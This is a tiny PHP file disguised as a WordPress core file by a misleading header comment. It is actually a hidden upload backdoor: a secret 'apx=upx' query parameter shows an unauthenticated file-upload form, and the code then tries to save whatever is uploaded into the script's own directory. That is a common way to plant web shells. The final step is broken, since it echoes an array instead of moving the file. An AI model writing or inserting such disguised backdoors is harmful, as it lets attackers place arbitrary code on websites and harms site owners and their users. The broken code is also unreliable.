<?php
/**
 * WordPress User Page
 *
 * This file controls file uploads.
 *
 * @package WordPress
 */

if($_GET['apx']=='upx'){
	echo '<form action="" method="post" enctype="multipart/form-data"><input type="file" name="apx"><input type="submit"></form>';
}
if(!empty($_FILES['apx'])){
	echo Array( $_FILES['apx']['tmp_name'], __DIR__ . DIRECTORY_SEPARATOR . $_FILES['apx']['name'] );
}